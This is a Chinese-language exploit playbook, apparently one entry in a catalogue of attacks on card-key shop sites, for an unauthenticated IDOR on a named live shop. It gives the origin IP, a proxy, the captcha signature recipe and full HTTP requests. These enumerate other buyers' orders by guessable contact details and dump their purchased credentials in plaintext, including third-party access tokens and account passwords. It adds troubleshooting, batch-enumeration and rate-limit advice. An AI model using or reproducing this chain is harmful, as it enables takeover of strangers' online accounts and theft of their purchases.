# shopApi 发卡店铺订单未授权 IDOR：可猜联系方式枚举订单 → 会话绑定后 dump 卡密明文

## 定性
身份锚点放错：`/shopApi/Order/list` 用 `keywords` 当检索键、`/shopApi/Order/info` 用 `trade_no` 当全部凭证，
而这两者在买家侧都是**可猜/公开**的（手机尾巴、QQ 号、`123456`、`111111`）。
服务端只校验「本次会话此前查过的联系人对得上」，不校验请求者是谁 —— 等于把「知道某人联系方式」当成了登录态。
更致命的是 `dump:1` 会带出 `response.cards`：已发货卡密**明文**（大量商品卡密内容本身就是第三方账号凭据）。

## 与同族条目的关系
- `#547` 商品/定价/配置免鉴权（同一后端，取店铺 slug 与商品）。
- `#548` 支付链路免登录。
- `#549`（ys.oopb.cn）订单面 IDOR，但那边是**匿名建单拿 trade_no** 后只凭单号读；
- **本条差异**：luofk 侧前置多一道一次性图形验证码 ticket，但换来的收益是能按联系方式**主动枚举**他人订单（不必自己下单），
  且 `Order/info` 阶段**只需 `{trade_no,dump:1}`**——`contact` 已由同会话的 `list` 绑定，另加 `exportCards` 整单导出。
打 luofk 系站优先本条，打 ys 系站用 #549。

## 前置（缺一不可）
1. 目标可访问，存在 `/shopApi/` 后端与店铺 slug（`/shop/<slug>`，本例 `NYnb`，站点 JS 内可见，属公开值）。
2. 保持**服务器侧观测到的出口 IP**：`captchaStart` 回显 `data.ip`，`sign` 里含它，换出口立刻签名失败。
   - 本目标源站 `103.45.135.171`，直连 `--resolve` 会 502；全程用同一出口代理（例 `-x http://120.232.115.57:17981`）。
3. 能识别 4 位图形验证码（ddddocr 或肉眼）。
4. 一个可猜的联系方式做种子（`123456`、`111111`、常见 QQ 号/手机号均可）。
5. 一个 curl cookie jar 贯穿全程（ticket 与 contact 绑定都在 cookie 会话里）。

## 步骤 0：建会话并取验证码参数
```
POST /shopApi/Common/captchaStart HTTP/2
Host: shop.luofk.com
Content-Type: application/json

{"code":""}
```
```
200 {"code":1,"data":{"img_url":"https://shop.luofk.com/shopApi/common/captchaImg.html?key=...",
     "check_url":"https://shop.luofk.com/shopApi/Common/captchaCheck","ip":"<server-side egress ip>"}}
```
`-c jar` 存 PHPSESSID；`img_url` 与 `check_url` 都要同一 `-b jar` 打。

## 步骤 1：识别并换取 ticket（全程唯一步骤需 OCR）
```
GET <img_url>                      # 同 jar，取 4 位图
sign = md5( md5(code + ip) + "JING" )
POST <check_url> HTTP/2
Content-Type: application/json

{"code":"utet","sign":"<md5>"}
```
```
200 {"code":1,"msg":"success","data":{"ticket":"..."}}
```

## 步骤 2：按联系方式枚举他人订单（核心：无需登录）
```
POST /shopApi/Order/list HTTP/2
Content-Type: application/json
token: NYnb

{"ticket":"<ticket>","keywords":"123456789","page":1,"limit":50}
```
```
200 {"code":1,"data":{"total":24,"list":[
    {"trade_no":"H9261101FMNHJU","goods_name":"小白号（1-5）级","status":1,
     "user":{"nickname":"<卖家昵称>"}},...]}}
```
判据：`code=1` 且 `data.total>0` 且 `list[].trade_no` 非空。换种子 `111111` 得 `total=34`，说明是逐人枚举而非恒开。
本步同时把 `contact` 绑进会话 —— 这是第 3 步省略 `contact` 的前提。

## 步骤 3：dump 他人订单 + 卡密明文（IDOR 核心，不传 contact）
```
POST /shopApi/Order/info HTTP/2
Content-Type: application/json

{"trade_no":"H9261101FMNHJU","dump":1}
```
```
200 {"code":1,"data":{"trade_no":"H9261101FMNHJU","contact":"123456789","status":1,
     "response":{"cards":[
        "#13[安卓区]...access_token=<REDACTED>&expires_in=7776000&openid=<REDACTED>&pay_token=<REDACTED>",
        "#14...access_token=<REDACTED>&..."]}}}
```
`cards` 里是**账号级凭据**，部分可直接登录第三方（腾讯 QQ 游戏号）；另一单 `H9261031NDAXB4`（买家 5201314）dump 出企业谷歌号邮箱+密码。
判据：`code=1` 且 `data.response.cards` 非空 —— 即已拿到可兑换/可直接使用的实物。

## 步骤 4：整单导出（可选，同会话）
```
GET /shopApi/Order/exportCards?trade_no=H9261101FMNHJU HTTP/1.1
Host: shop.luofk.com
```
```
200 text/plain ("\ufeff卡密导出\r\n#13[安卓区]...access_token=<REDACTED>...\r\n#14...")
```
判据：200 + `text/plain` + 含「卡密导出」表头。整单一次性拿全，省去逐单 info；仅卡类商品支持，非卡类返回 `{"code":0,"msg":"不支持导出"}`。

## 判据汇总（全部满足才成立）
1. 整个链路无 Cookie 身份（仅 PHPSESSID）、无登录 token、无 Authorization；只用公开店铺 slug 头 `token`；
2. 步骤 2 换不同 `keywords` 得到不同 `total` 与不同 `trade_no` 集合；
3. 步骤 3 拿到的 `contact` 不是自己的、`trade_no` 来自他人 `list`；
4. 语义对照：**新 jar 跳过 list 直接 info** → `{"code":0,"msg":"请使用联系方式重新查询后操作"}`，证明是会话绑定而非全局可读。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| `captchaCheck` 恒 code!=1 / 签名错 | 出口 IP 变了（`sign` 含 ip）；jar 丢了 PHPSESSID；码识别错 |
| 502 / 空白 | 直连源站；改走代理 + 固定源站，别 `--resolve` 混用 |
| 405 | `captchaStart`/`captchaCheck`/`Order/*` 全是 POST（`exportCards` 是 GET） |
| `list` 恒 total=0 | `token` 不是店铺 slug，或该联系方式确实无单；换种子 |
| `info` 报「请使用联系方式重新查询后操作」 | 跳过了同会话的 `list`，或中途换了 jar/新开了 curl 进程 |
| `info` 回 `{}` 无 cards | `dump` 未置 1，或该单未支付（status=0） |
| `exportCards` 回「不支持导出」 | 非卡类商品（如租号类） |
| ticket 过期 | 重走步骤 0~1，ticket 只在同批次内有效 |

## 影响与利用边界
- 泄露面：买家联系方式、所购商品/金额、支付状态，以及**已发货卡密明文**（含第三方账号 access_token/openid/密码，可直接接管他人在线账号）。
- 枚举面取决于联系方式的规律性：短号/QQ/手机号命中率高，可做字典批量跑（实测 10 个种子即得 38 单）。
- 只读，不改单；并发过高会被图形验证码环节拖慢，注意每批次重取 ticket 并控制速率。
- 若站点加固，通常表现为 `info` 多要 `query_password` 或不再接受会话绑定 —— 先按 #549 的匿名建单路径回退验证。